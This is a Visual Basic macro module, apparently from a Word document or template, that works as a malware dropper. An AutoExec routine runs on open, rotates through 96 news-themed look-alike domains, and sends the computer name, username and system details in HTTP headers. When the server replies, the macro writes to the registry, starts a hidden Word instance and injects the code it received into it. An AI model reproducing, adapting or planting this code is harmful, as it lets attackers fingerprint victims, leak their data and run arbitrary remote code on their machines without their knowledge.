Option Explicit

Public xmlhttp, currentIndex, userID, domains, link, startTime
Sub AutoExec()
    On Error Resume Next
    Application.OnTime Now + TimeValue("00:00:03"), "getData"
End Sub

Sub get_rss()
    On Error Resume Next
    Err.Clear
    xmlhttp.Open "GET", link, True
    xmlhttp.setRequestHeader "humanity", userID
    xmlhttp.setRequestHeader "hardwareid", Environ("COMPUTERNAME")
    xmlhttp.setRequestHeader "userid", Environ("Username")
    xmlhttp.setRequestHeader "display", System.HorizontalResolution & "x" & System.VerticalResolution
    xmlhttp.setRequestHeader "locale", System.LanguageDesignation
    xmlhttp.setRequestHeader "ver", System.Version
    xmlhttp.setRequestHeader "proc", Environ("NUMBER_OF_PROCESSORS")
    xmlhttp.send
    Application.OnTime Now + TimeValue("00:00:05"), "get_response"
End Sub
Sub get_response()
    On Error Resume Next
    If xmlhttp.readyState <> 4 Then
        xmlhttp.abort
        If InStr(1, link, "https") > 0 Then
            link = Replace(link, "https", "http")
            get_rss
            Exit Sub
        End If
    Else
        If (Mid(xmlhttp.responseText, 1, 4) = "@--@") Then
            complete (Mid(xmlhttp.responseText, 5, Len(xmlhttp.responseText)))
        End If
    End If
    If Timer - startTime > 60 Then
        End
    End If
    currentIndex = (currentIndex + 1) Mod 96
    link = domains(currentIndex)
    get_rss
End Sub
Sub complete(temp_str)
    On Error Resume Next
    Dim complete_arr() As String
    Dim objApp As Object, docum As Object
    complete_arr = Split(temp_str, "###")
    CreateObject(complete_arr(0)).RegWrite Replace(complete_arr(1), "VERSION", Application.Version), 1, complete_arr(2)
    Set objApp = CreateObject(complete_arr(3))
    objApp.Visible = 0
    Set docum = objApp.Documents.Add
    docum.VBProject.VBComponents(complete_arr(4)).CodeModule.AddFromString complete_arr(6)
    objApp.OnTime Now + TimeValue("00:00:1"), "check_rss"
End Sub

Sub getData()
    On Error Resume Next
    Dim lasttime As Long, i As Long, minutes As Long
    Dim tempname() As String
    lasttime = 0
    minutes = Int((5 - 1 + 1) * Rnd + 1)
    userID = ""
    For i = 1 To Application.Templates.Count - 1
        tempname = Split(Application.Templates.Item(i).Name, "_")
        If Len(tempname(0)) = 10 And IsNumeric(tempname(0)) Then
            If CDbl(tempname(0)) > lasttime Then
                If DateDiff("s", "01/01/2077 00:00:00", Now()) + tempname(0) > minutes Then
                    lasttime = tempname(0)
                    userID = Split(tempname(UBound(tempname)), ".")(0)
                End If
            End If
        End If
    Next i
    If Len(userID) > 0 Then
        loadInfo
    End If
End Sub

Sub loadInfo()
    On Error Resume Next
    Dim cores As Variant, suffixes As Variant, the As Variant
    Dim idx As Long, i As Long, j As Long, startIndex As Long
    cores = Array("news", "world", "region", "city", "europe", "asia")
    suffixes = Array("times", "post", "gazette", "today", "chronicle", "journal", "bulletin", "press")
    ReDim domains(0 To 96 - 1)
    idx = 0
    For i = 0 To UBound(cores)
        For j = 0 To UBound(suffixes)
            For Each the In Array("the", "")
                domains(idx) = "https://" & LCase(the & cores(i) & suffixes(j)) & ".com"
                idx = idx + 1
            Next the
        Next j
    Next i
    Set xmlhttp = CreateObject("MSXML2.ServerXMLHTTP")
    startIndex = 36 Mod 96
    currentIndex = startIndex
    startTime = Timer
    link = domains(currentIndex)
    get_rss
End Sub
